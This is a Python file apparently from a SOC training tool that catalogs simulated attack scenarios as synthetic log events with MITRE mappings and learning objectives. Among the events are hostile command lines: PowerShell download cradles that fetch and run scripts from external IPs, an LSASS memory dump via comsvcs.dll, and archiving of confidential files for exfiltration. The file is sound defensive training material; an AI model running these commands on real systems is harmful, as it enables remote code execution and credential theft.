"""
AttackTrace SOC Replay Lab Scenarios Catalog.
Pre-packaged multi-stage simulated attack scenarios designed for analyst training,
interview demonstrations, and dynamic detection/correlation testing.
"""

from typing import List, Dict, Any, Optional

REPLAY_SCENARIOS: List[Dict[str, Any]] = [
    {
        "scenario_id": "SCENARIO-01",
        "name": "External Brute Force to Account Compromise",
        "difficulty": "Entry-Level",
        "estimated_duration": "2 mins",
        "description": (
            "An external adversary targets the Active Directory account 'finance_admin' from an overseas TOR exit node. "
            "After multiple failed authentications within 10 minutes, the adversary succeeds in guessing the password, "
            "establishing an interactive remote session and running reconnaissance discovery commands."
        ),
        "mitre_tactics": ["Initial Access", "Discovery"],
        "learning_objectives": [
            "Identify the correlation between Event ID 4625 (Failed Logon) and Event ID 4624 (Successful Logon).",
            "Differentiate internal lateral movement from non-RFC1918 public IP external logins.",
            "Recognize immediate post-compromise reconnaissance commands like whoami and net user."
        ],
        "stages": [
            {
                "stage_number": 1,
                "stage_title": "External Password Spray & Brute Force",
                "explanation": "Five consecutive failed logons (Windows Event 4625) originating from external IP 185.220.101.45 targeting finance_admin.",
                "mitre_tactic": "Initial Access",
                "mitre_technique_id": "T1110.001",
                "events": [
                    {
                        "source_type": "windows_security",
                        "event_category": "authentication",
                        "event_id_code": "4625",
                        "username": "finance_admin",
                        "hostname": "DC01.ATTACKTRACE.INTERNAL",
                        "source_ip": "185.220.101.45",
                        "event_description": "An account failed to log on. Substatus 0xC000006A (User name exists, but password is bad).",
                        "severity": "LOW",
                        "raw_payload": {"EventID": 4625, "LogonType": 3, "FailureReason": "BadPassword"}
                    },
                    {
                        "source_type": "windows_security",
                        "event_category": "authentication",
                        "event_id_code": "4625",
                        "username": "finance_admin",
                        "hostname": "DC01.ATTACKTRACE.INTERNAL",
                        "source_ip": "185.220.101.45",
                        "event_description": "An account failed to log on. Substatus 0xC000006A (User name exists, but password is bad).",
                        "severity": "LOW",
                        "raw_payload": {"EventID": 4625, "LogonType": 3, "FailureReason": "BadPassword"}
                    },
                    {
                        "source_type": "windows_security",
                        "event_category": "authentication",
                        "event_id_code": "4625",
                        "username": "finance_admin",
                        "hostname": "DC01.ATTACKTRACE.INTERNAL",
                        "source_ip": "185.220.101.45",
                        "event_description": "An account failed to log on. Substatus 0xC000006A (User name exists, but password is bad).",
                        "severity": "LOW",
                        "raw_payload": {"EventID": 4625, "LogonType": 3, "FailureReason": "BadPassword"}
                    },
                    {
                        "source_type": "windows_security",
                        "event_category": "authentication",
                        "event_id_code": "4625",
                        "username": "finance_admin",
                        "hostname": "DC01.ATTACKTRACE.INTERNAL",
                        "source_ip": "185.220.101.45",
                        "event_description": "An account failed to log on. Substatus 0xC000006A (User name exists, but password is bad).",
                        "severity": "LOW",
                        "raw_payload": {"EventID": 4625, "LogonType": 3, "FailureReason": "BadPassword"}
                    },
                    {
                        "source_type": "windows_security",
                        "event_category": "authentication",
                        "event_id_code": "4625",
                        "username": "finance_admin",
                        "hostname": "DC01.ATTACKTRACE.INTERNAL",
                        "source_ip": "185.220.101.45",
                        "event_description": "An account failed to log on. Substatus 0xC000006A (User name exists, but password is bad).",
                        "severity": "LOW",
                        "raw_payload": {"EventID": 4625, "LogonType": 3, "FailureReason": "BadPassword"}
                    }
                ]
            },
            {
                "stage_number": 2,
                "stage_title": "Successful Interactive Logon",
                "explanation": "Adversary successfully authenticates (Event 4624 LogonType 10 RemoteInteractive) from the same external IP 185.220.101.45.",
                "mitre_tactic": "Initial Access",
                "mitre_technique_id": "T1078",
                "events": [
                    {
                        "source_type": "windows_security",
                        "event_category": "authentication",
                        "event_id_code": "4624",
                        "username": "finance_admin",
                        "hostname": "WKSTN-FIN-01",
                        "source_ip": "185.220.101.45",
                        "event_description": "An account was successfully logged on. LogonType 10 (RemoteInteractive / RDP).",
                        "severity": "HIGH",
                        "raw_payload": {"EventID": 4624, "LogonType": 10, "AuthPackage": "Negotiate"}
                    }
                ]
            },
            {
                "stage_number": 3,
                "stage_title": "Host & Domain Discovery",
                "explanation": "Adversary executes discovery utilities via cmd.exe to map active domain privileges.",
                "mitre_tactic": "Discovery",
                "mitre_technique_id": "T1087.002",
                "events": [
                    {
                        "source_type": "sysmon",
                        "event_category": "process",
                        "event_id_code": "1",
                        "username": "finance_admin",
                        "hostname": "WKSTN-FIN-01",
                        "process_name": "whoami.exe",
                        "process_command_line": "whoami.exe /all",
                        "parent_process_name": "cmd.exe",
                        "event_description": "Process Create: whoami.exe executed to inspect user security tokens and group memberships.",
                        "severity": "INFORMATIONAL",
                        "raw_payload": {"EventID": 1, "Image": "C:\\Windows\\System32\\whoami.exe"}
                    },
                    {
                        "source_type": "sysmon",
                        "event_category": "process",
                        "event_id_code": "1",
                        "username": "finance_admin",
                        "hostname": "WKSTN-FIN-01",
                        "process_name": "net.exe",
                        "process_command_line": "net.exe group \"Domain Admins\" /domain",
                        "parent_process_name": "cmd.exe",
                        "event_description": "Process Create: net.exe queried members of high-privilege Domain Admins group.",
                        "severity": "LOW",
                        "raw_payload": {"EventID": 1, "Image": "C:\\Windows\\System32\\net.exe"}
                    }
                ]
            }
        ]
    },
    {
        "scenario_id": "SCENARIO-02",
        "name": "Spearphishing Attachment to PowerShell Cradle",
        "difficulty": "Intermediate",
        "estimated_duration": "3 mins",
        "description": (
            "A targeted employee opens a weaponized Word invoice ('Q1_Invoice_Overdue.docm'). "
            "Embedded VBA macro executes and spawns an interactive PowerShell command interpreter, "
            "which runs an in-memory download cradle to pull second-stage payloads from a C2 staging server."
        ),
        "mitre_tactics": ["Initial Access", "Execution"],
        "learning_objectives": [
            "Spot anomalous parent-child execution patterns (winword.exe spawning powershell.exe).",
            "Identify web cradle download patterns (DownloadString, WebClient, -w hidden, -enc).",
            "Recommend GPO Attack Surface Reduction (ASR) rules to prevent Office child processes."
        ],
        "stages": [
            {
                "stage_number": 1,
                "stage_title": "Weaponized Document Execution",
                "explanation": "Microsoft Word spawns powershell.exe with hidden window parameters upon user macro enable.",
                "mitre_tactic": "Initial Access",
                "mitre_technique_id": "T1566.001",
                "events": [
                    {
                        "source_type": "sysmon",
                        "event_category": "process",
                        "event_id_code": "1",
                        "username": "sarah.connor",
                        "hostname": "WKSTN-ENG-08",
                        "process_name": "powershell.exe",
                        "process_command_line": "powershell.exe -w hidden -nop -enc SQBuAHYAbwBrAGUALQBXAGUAYgBSAGUAcQB1AGUAcwB0AA==",
                        "parent_process_name": "WINWORD.EXE",
                        "event_description": "Process Create: WINWORD.EXE spawned interactive PowerShell interpreter with hidden execution flags.",
                        "severity": "HIGH",
                        "raw_payload": {"EventID": 1, "ParentImage": "C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE"}
                    }
                ]
            },
            {
                "stage_number": 2,
                "stage_title": "In-Memory Web Cradle Download",
                "explanation": "PowerShell executes WebClient DownloadString cradle retrieving remote staging payload from 45.33.32.156:8080.",
                "mitre_tactic": "Execution",
                "mitre_technique_id": "T1059.001",
                "events": [
                    {
                        "source_type": "sysmon",
                        "event_category": "process",
                        "event_id_code": "1",
                        "username": "sarah.connor",
                        "hostname": "WKSTN-ENG-08",
                        "process_name": "powershell.exe",
                        "process_command_line": "powershell.exe -nop -c \"IEX (New-Object Net.WebClient).DownloadString('http://45.33.32.156:8080/stage2.ps1')\"",
                        "parent_process_name": "powershell.exe",
                        "event_description": "Process Create: In-memory WebClient download cradle pulling remote staging script.",
                        "severity": "HIGH",
                        "raw_payload": {"EventID": 1, "CommandLine": "IEX (New-Object Net.WebClient).DownloadString"}
                    },
                    {
                        "source_type": "sysmon",
                        "event_category": "network",
                        "event_id_code": "3",
                        "username": "sarah.connor",
                        "hostname": "WKSTN-ENG-08",
                        "source_ip": "10.0.1.45",
                        "destination_ip": "45.33.32.156",
                        "destination_port": 8080,
                        "event_description": "Network connection detected: powershell.exe outbound TCP to 45.33.32.156 on port 8080.",
                        "severity": "MEDIUM",
                        "raw_payload": {"EventID": 3, "DestinationPort": 8080, "Initiated": True}
                    }
                ]
            }
        ]
    },
    {
        "scenario_id": "SCENARIO-03",
        "name": "Credential Dumping via LSASS Memory Access",
        "difficulty": "Intermediate",
        "estimated_duration": "3 mins",
        "description": (
            "An adversary holding local administrative privileges on a corporate workstation "
            "attempts to dump the memory of the Local Security Authority Subsystem Service (LSASS) "
            "to extract cached plaintext credentials, NTLM hashes, and Kerberos tickets."
        ),
        "mitre_tactics": ["Credential Access"],
        "learning_objectives": [
            "Interpret Sysmon Event ID 10 (ProcessAccess) and recognize suspicious GrantedAccess masks (0x1010 / 0x1fffff).",
            "Understand why LSASS targeting requires immediate P1 host containment and fleet-wide password resets.",
            "Formulate GPO Credential Guard recommendations to prevent un-sandboxed memory reads."
        ],
        "stages": [
            {
                "stage_number": 1,
                "stage_title": "Privilege Verification & Process Preparation",
                "explanation": "Attacker verifies elevated SeDebugPrivilege token rights on endpoint WKSTN-ACC-03.",
                "mitre_tactic": "Privilege Escalation",
                "mitre_technique_id": "T1078",
                "events": [
                    {
                        "source_type": "windows_security",
                        "event_category": "process",
                        "event_id_code": "4688",
                        "username": "m.scott",
                        "hostname": "WKSTN-ACC-03",
                        "process_name": "whoami.exe",
                        "process_command_line": "whoami /priv",
                        "parent_process_name": "cmd.exe",
                        "event_description": "Process Create: whoami /priv verified SeDebugPrivilege is enabled.",
                        "severity": "LOW",
                        "raw_payload": {"EventID": 4688}
                    }
                ]
            },
            {
                "stage_number": 2,
                "stage_title": "LSASS Memory Handle Request",
                "explanation": "Sysmon Event ID 10 detects rundll32.exe requesting PROCESS_VM_READ access mask 0x1010 to lsass.exe process memory.",
                "mitre_tactic": "Credential Access",
                "mitre_technique_id": "T1003.001",
                "events": [
                    {
                        "source_type": "sysmon",
                        "event_category": "credential_access",
                        "event_id_code": "10",
                        "username": "m.scott",
                        "hostname": "WKSTN-ACC-03",
                        "process_name": "rundll32.exe",
                        "process_command_line": "rundll32.exe C:\\Windows\\System32\\comsvcs.dll, MiniDump 648 C:\\temp\\lsass.dmp full",
                        "event_description": "Process Access: rundll32.exe requested memory read handle to lsass.exe with access mask 0x1010.",
                        "severity": "CRITICAL",
                        "raw_payload": {
                            "EventID": 10,
                            "SourceImage": "C:\\Windows\\System32\\rundll32.exe",
                            "TargetImage": "C:\\Windows\\System32\\lsass.exe",
                            "GrantedAccess": "0x1010"
                        }
                    }
                ]
            }
        ]
    },
    {
        "scenario_id": "SCENARIO-04",
        "name": "High-Volume Data Exfiltration Spike",
        "difficulty": "Intermediate",
        "estimated_duration": "3 mins",
        "description": (
            "After gathering internal financial spreadsheets and patent documentation, "
            "the adversary uses command-line utilities to compress the files into an encrypted archive "
            "and transmits over 85MB of data to an external command-and-control server on port 4444."
        ),
        "mitre_tactics": ["Collection", "Exfiltration", "Command and Control"],
        "learning_objectives": [
            "Detect data compression staging utilities (7z, winrar) in user temp directories.",
            "Identify anomalous volume spikes in NetFlow and firewall egress logs.",
            "Deploy perimeter firewall egress blocks and isolate the staging workstation."
        ],
        "stages": [
            {
                "stage_number": 1,
                "stage_title": "Data Staging & Compression",
                "explanation": "Attacker archives confidential company data into %TEMP%\\exfil_staged.7z using 7za.exe utility.",
                "mitre_tactic": "Collection",
                "mitre_technique_id": "T1005",
                "events": [
                    {
                        "source_type": "sysmon",
                        "event_category": "process",
                        "event_id_code": "1",
                        "username": "david.wallace",
                        "hostname": "WKSTN-EXEC-02",
                        "process_name": "7za.exe",
                        "process_command_line": "7za.exe a -t7z -pSecretP@ss C:\\temp\\exfil_staged.7z C:\\Users\\david.wallace\\Documents\\Confidential\\*",
                        "parent_process_name": "cmd.exe",
                        "event_description": "Process Create: 7za.exe created password-protected archive of confidential corporate documents.",
                        "severity": "MEDIUM",
                        "raw_payload": {"EventID": 1, "Image": "C:\\temp\\7za.exe"}
                    }
                ]
            },
            {
                "stage_number": 2,
                "stage_title": "Outbound High-Volume Egress Transfer",
                "explanation": "Outbound TCP connection established to 198.51.100.89:4444 exfiltrating 85MB of compressed payload.",
                "mitre_tactic": "Exfiltration",
                "mitre_technique_id": "T1048",
                "events": [
                    {
                        "source_type": "firewall_network",
                        "event_category": "network",
                        "event_id_code": "netflow_egress",
                        "username": "david.wallace",
                        "hostname": "WKSTN-EXEC-02",
                        "source_ip": "10.0.1.18",
                        "destination_ip": "198.51.100.89",
                        "destination_port": 4444,
                        "event_description": "Firewall flow: 89,128,960 bytes transferred outbound to external IP 198.51.100.89 on port 4444.",
                        "severity": "HIGH",
                        "raw_payload": {
                            "SentBytes": 89128960,
                            "Protocol": "TCP",
                            "Direction": "Outbound",
                            "DestinationPort": 4444
                        }
                    }
                ]
            }
        ]
    },
    {
        "scenario_id": "SCENARIO-05",
        "name": "Full Multi-Stage Cyber Kill Chain",
        "difficulty": "Advanced",
        "estimated_duration": "5 mins",
        "description": (
            "A comprehensive enterprise compromise walkthrough connecting all phases: "
            "External password spray -> Interactive logon -> Weaponized Office attachment -> "
            "PowerShell web cradle -> Privilege escalation group modification -> LSASS credential dumping -> "
            "C2 beaconing -> Mass data exfiltration."
        ),
        "mitre_tactics": [
            "Initial Access",
            "Execution",
            "Persistence",
            "Privilege Escalation",
            "Credential Access",
            "Command and Control",
            "Exfiltration"
        ],
        "learning_objectives": [
            "Demonstrate complete identity-to-endpoint threat correlation across 7 distinct attack stages.",
            "Explain how the AttackTrace correlation engine groups alerts by shared pivots (user:jdoe, host:WKSTN-FIN-04).",
            "Present a chronological attack story reconstruction with explicit Telemetry Gap detection during an interview."
        ],
        "stages": [
            {
                "stage_number": 1,
                "stage_title": "Stage 1: External Authentication & Access",
                "explanation": "Repeated failed logons followed by successful external interactive logon for user 'jdoe' from 185.220.101.45.",
                "mitre_tactic": "Initial Access",
                "mitre_technique_id": "T1110.001",
                "events": [
                    {
                        "source_type": "windows_security",
                        "event_category": "authentication",
                        "event_id_code": "4625",
                        "username": "jdoe",
                        "hostname": "DC01.ATTACKTRACE.INTERNAL",
                        "source_ip": "185.220.101.45",
                        "event_description": "Failed logon: bad password for user jdoe.",
                        "severity": "LOW",
                        "raw_payload": {"EventID": 4625}
                    },
                    {
                        "source_type": "windows_security",
                        "event_category": "authentication",
                        "event_id_code": "4625",
                        "username": "jdoe",
                        "hostname": "DC01.ATTACKTRACE.INTERNAL",
                        "source_ip": "185.220.101.45",
                        "event_description": "Failed logon: bad password for user jdoe.",
                        "severity": "LOW",
                        "raw_payload": {"EventID": 4625}
                    },
                    {
                        "source_type": "windows_security",
                        "event_category": "authentication",
                        "event_id_code": "4625",
                        "username": "jdoe",
                        "hostname": "DC01.ATTACKTRACE.INTERNAL",
                        "source_ip": "185.220.101.45",
                        "event_description": "Failed logon: bad password for user jdoe.",
                        "severity": "LOW",
                        "raw_payload": {"EventID": 4625}
                    },
                    {
                        "source_type": "windows_security",
                        "event_category": "authentication",
                        "event_id_code": "4625",
                        "username": "jdoe",
                        "hostname": "DC01.ATTACKTRACE.INTERNAL",
                        "source_ip": "185.220.101.45",
                        "event_description": "Failed logon: bad password for user jdoe.",
                        "severity": "LOW",
                        "raw_payload": {"EventID": 4625}
                    },
                    {
                        "source_type": "windows_security",
                        "event_category": "authentication",
                        "event_id_code": "4625",
                        "username": "jdoe",
                        "hostname": "DC01.ATTACKTRACE.INTERNAL",
                        "source_ip": "185.220.101.45",
                        "event_description": "Failed logon: bad password for user jdoe.",
                        "severity": "LOW",
                        "raw_payload": {"EventID": 4625}
                    },
                    {
                        "source_type": "windows_security",
                        "event_category": "authentication",
                        "event_id_code": "4624",
                        "username": "jdoe",
                        "hostname": "WKSTN-FIN-04",
                        "source_ip": "185.220.101.45",
                        "event_description": "Successful logon: interactive logon for user jdoe.",
                        "severity": "HIGH",
                        "raw_payload": {"EventID": 4624, "LogonType": 10}
                    }
                ]
            },
            {
                "stage_number": 2,
                "stage_title": "Stage 2: Endpoint Payload Execution",
                "explanation": "Word macro launches PowerShell web cradle downloading in-memory beacon.",
                "mitre_tactic": "Execution",
                "mitre_technique_id": "T1059.001",
                "events": [
                    {
                        "source_type": "sysmon",
                        "event_category": "process",
                        "event_id_code": "1",
                        "username": "jdoe",
                        "hostname": "WKSTN-FIN-04",
                        "process_name": "powershell.exe",
                        "process_command_line": "powershell.exe -w hidden -nop -c \"(New-Object Net.WebClient).DownloadString('http://185.220.101.45/stage1.ps1')\"",
                        "parent_process_name": "WINWORD.EXE",
                        "event_description": "Process Create: WINWORD.EXE spawned PowerShell download cradle.",
                        "severity": "HIGH",
                        "raw_payload": {"EventID": 1}
                    }
                ]
            },
            {
                "stage_number": 3,
                "stage_title": "Stage 3: Privilege Escalation",
                "explanation": "Compromised account added to high-privilege Domain Admins Active Directory group.",
                "mitre_tactic": "Privilege Escalation",
                "mitre_technique_id": "T1098",
                "events": [
                    {
                        "source_type": "windows_security",
                        "event_category": "privilege_escalation",
                        "event_id_code": "4728",
                        "username": "jdoe",
                        "hostname": "DC01.ATTACKTRACE.INTERNAL",
                        "event_description": "A member was added to a security-enabled global group: TargetGroupName Domain Admins, Member: jdoe.",
                        "severity": "CRITICAL",
                        "raw_payload": {"EventID": 4728, "TargetGroupName": "Domain Admins"}
                    }
                ]
            },
            {
                "stage_number": 4,
                "stage_title": "Stage 4: Credential Dumping",
                "explanation": "Attacker targets LSASS process memory to harvest domain administrator credentials.",
                "mitre_tactic": "Credential Access",
                "mitre_technique_id": "T1003.001",
                "events": [
                    {
                        "source_type": "sysmon",
                        "event_category": "credential_access",
                        "event_id_code": "10",
                        "username": "jdoe",
                        "hostname": "WKSTN-FIN-04",
                        "process_name": "rundll32.exe",
                        "process_command_line": "rundll32.exe comsvcs.dll, MiniDump 648 C:\\temp\\lsass.dmp full",
                        "event_description": "Process Access: TargetImage lsass.exe GrantedAccess 0x1010 requested by rundll32.exe.",
                        "severity": "CRITICAL",
                        "raw_payload": {"EventID": 10, "TargetImage": "C:\\Windows\\System32\\lsass.exe", "GrantedAccess": "0x1010"}
                    }
                ]
            },
            {
                "stage_number": 5,
                "stage_title": "Stage 5: C2 Beaconing & Exfiltration",
                "explanation": "Outbound TCP connection established to 185.220.101.45:4444 transferring 74MB of staged corporate data.",
                "mitre_tactic": "Exfiltration",
                "mitre_technique_id": "T1048",
                "events": [
                    {
                        "source_type": "sysmon",
                        "event_category": "network",
                        "event_id_code": "3",
                        "username": "jdoe",
                        "hostname": "WKSTN-FIN-04",
                        "source_ip": "10.0.1.45",
                        "destination_ip": "185.220.101.45",
                        "destination_port": 4444,
                        "event_description": "Network connection detected: outbound connection to known C2 port 4444.",
                        "severity": "HIGH",
                        "raw_payload": {"EventID": 3, "DestinationPort": 4444}
                    },
                    {
                        "source_type": "firewall_network",
                        "event_category": "network",
                        "event_id_code": "netflow_egress",
                        "username": "jdoe",
                        "hostname": "WKSTN-FIN-04",
                        "source_ip": "10.0.1.45",
                        "destination_ip": "185.220.101.45",
                        "destination_port": 4444,
                        "event_description": "Firewall flow: 77,594,624 bytes transferred outbound to external IP 185.220.101.45.",
                        "severity": "HIGH",
                        "raw_payload": {"SentBytes": 77594624, "DestinationPort": 4444}
                    }
                ]
            }
        ]
    }
]


class ScenarioService:
    @staticmethod
    def get_all_scenarios() -> List[Dict[str, Any]]:
        summaries = []
        for s in REPLAY_SCENARIOS:
            total_events = sum(len(st["events"]) for st in s["stages"])
            summaries.append({
                "scenario_id": s["scenario_id"],
                "name": s["name"],
                "difficulty": s["difficulty"],
                "estimated_duration": s["estimated_duration"],
                "description": s["description"],
                "mitre_tactics": s["mitre_tactics"],
                "total_stages": len(s["stages"]),
                "total_events": total_events
            })
        return summaries

    @staticmethod
    def get_scenario_by_id(scenario_id: str) -> Optional[Dict[str, Any]]:
        clean_id = scenario_id.upper()
        for s in REPLAY_SCENARIOS:
            if s["scenario_id"].upper() == clean_id:
                total_events = sum(len(st["events"]) for st in s["stages"])
                res = dict(s)
                res["total_stages"] = len(s["stages"])
                res["total_events"] = total_events
                res["stages"] = [
                    {
                        "stage_number": st["stage_number"],
                        "stage_title": st["stage_title"],
                        "explanation": st["explanation"],
                        "mitre_tactic": st["mitre_tactic"],
                        "mitre_technique_id": st["mitre_technique_id"],
                        "expected_event_count": len(st["events"])
                    }
                    for st in s["stages"]
                ]
                return res
        return None

    @staticmethod
    def get_stage_events(scenario_id: str, stage_number: int) -> List[Dict[str, Any]]:
        clean_id = scenario_id.upper()
        for s in REPLAY_SCENARIOS:
            if s["scenario_id"].upper() == clean_id:
                for st in s["stages"]:
                    if st["stage_number"] == stage_number:
                        return st["events"]
        return []

    @staticmethod
    def get_all_events_for_scenario(scenario_id: str) -> List[Dict[str, Any]]:
        clean_id = scenario_id.upper()
        events = []
        for s in REPLAY_SCENARIOS:
            if s["scenario_id"].upper() == clean_id:
                for st in s["stages"]:
                    events.extend(st["events"])
                break
        return events
